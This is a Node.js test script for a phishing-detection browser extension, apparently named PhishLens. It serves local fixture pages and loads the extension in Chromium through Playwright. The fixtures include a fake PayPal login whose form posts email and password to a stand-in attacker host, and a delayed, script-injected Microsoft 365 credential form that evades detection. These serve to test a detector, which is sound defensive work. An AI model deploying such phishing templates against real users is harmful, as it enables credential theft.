import { mkdirSync, rmSync } from 'node:fs';
import http from 'node:http';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright';

const __dirname = dirname(fileURLToPath(import.meta.url));
const extRoot = resolve(__dirname, '..');
const distPath = join(extRoot, 'dist');
const profileDir = join(extRoot, '.phishlens-live-profile');

const testServer = http.createServer((req, res) => {
  const path = req.url ?? '/';
  if (path === '/safe') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><html><head><title>Engineering Documentation Hub</title></head><body>
      <h1>Engineering Documentation Hub</h1>
      <p>Browse API references, release notes, and architecture guides.</p>
      <a href="/">Back to Test Index</a>
    </body></html>`);
    return;
  }
  if (path === '/suspicious') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><html><head><title>Microsoft Workspace Check</title></head><body>
      <h1>Workspace Sign In</h1>
      <p>Enter your work email address to continue to your team workspace.</p>
      <form action="#" method="post">
        <input type="email" name="email" placeholder="Work Email" />
        <button type="submit">Continue</button>
      </form>
    </body></html>`);
    return;
  }
  if (path === '/fraud') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><html><head>
      <title>PayPal Security Verification</title>
      <link rel="icon" href="https://www.paypal.com/favicon.ico" />
    </head><body>
      <h1>PayPal Account Alert</h1>
      <p>Security Alert: Unusual sign-in detected on your PayPal account. Verify your account within 24 hours to avoid suspension. Time remaining: 04:59.</p>
      <form action="https://drop-collect.evil-portal.top/steal" method="post">
        <input type="hidden" name="campaign" value="fraud_test" />
        <input type="email" name="email" placeholder="PayPal Email" />
        <input type="password" name="password" placeholder="Password" />
        <button type="submit">Confirm Identity</button>
      </form>
    </body></html>`);
    return;
  }
  if (path === '/cloaked-fraud') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html><html><head><title>Shared Document Preview</title></head><body>
      <h1>Document Preview</h1>
      <p>Preparing encrypted preview, please wait...</p>
      <script>
        const _u = atob('cGhpc2hsZW5z');
        setTimeout(() => {
          document.title = 'Microsoft 365 Account Verification';
          const modal = document.createElement('div');
          modal.style.cssText = 'position:fixed;top:40px;left:40px;z-index:9999;background:#fff;color:#111;padding:20px;border:1px solid #cbd5e1;';
          modal.innerHTML = '<h1>Microsoft 365 Security Alert</h1><p>Unusual sign-in detected. Verify your account within 24 hours to prevent suspension. Time remaining: 04:59.</p><form action="/collect" method="post"><input type="hidden" name="cloaked" value="1" /><input type="email" name="email" placeholder="Email" /><input type="password" name="password" placeholder="Password" /><button type="submit">Verify Account</button></form>';
          document.body.appendChild(modal);
        }, 350);
      </script>
    </body></html>`);
    return;
  }
  if (path === '/collect') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<html><body><h1>Submitted</h1></body></html>');
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end(`<!doctype html><html><head><title>PhishLens Live URL Test Index</title></head>
    <body style="font-family:sans-serif;padding:24px;background:#ffffff;color:#0f172a">
      <h1>PhishLens Live HTTP Test Links</h1>
      <p>Click any link below to test real-time URL + DOM + behavioral detection in a normal browser tab:</p>
      <ul>
        <li><a href="/safe">Safe Page (/safe)</a></li>
        <li><a href="/suspicious">Suspicious Page (/suspicious)</a></li>
        <li><a href="/fraud">Fraud / Phishing Page (/fraud)</a></li>
        <li><a href="/cloaked-fraud">Dynamic JS-Cloaked Fraud Page (/cloaked-fraud)</a></li>
      </ul>
    </body></html>`);
});

await new Promise((resolveListen) => testServer.listen(0, '127.0.0.1', resolveListen));
const addr = testServer.address();
const port = typeof addr === 'object' && addr ? addr.port : 0;
const testBaseUrl = `http://127.0.0.1:${port}`;

mkdirSync(profileDir, { recursive: true });
console.log('[PhishLens] Live test URLs available at:', testBaseUrl);
console.log('[PhishLens] Launching Chromium with unpacked extension:', distPath);

const context = await chromium.launchPersistentContext(profileDir, {
  channel: 'chromium',
  headless: false,
  viewport: null,
  args: [
    `--disable-extensions-except=${distPath}`,
    `--load-extension=${distPath}`,
    '--start-maximized',
  ],
});

let [serviceWorker] = context.serviceWorkers();
if (!serviceWorker) {
  serviceWorker = await context.waitForEvent('serviceworker');
}
const extensionId = new URL(serviceWorker.url()).host;

const page = context.pages()[0] ?? (await context.newPage());
await page.goto(testBaseUrl, { waitUntil: 'domcontentloaded' });

console.log(`[PhishLens] Extension loaded (ID: ${extensionId}).`);
console.log('[PhishLens] Close the browser window to exit.');

await new Promise((resolveExit) => {
  context.on('close', resolveExit);
});

testServer.close();
rmSync(profileDir, { recursive: true, force: true });
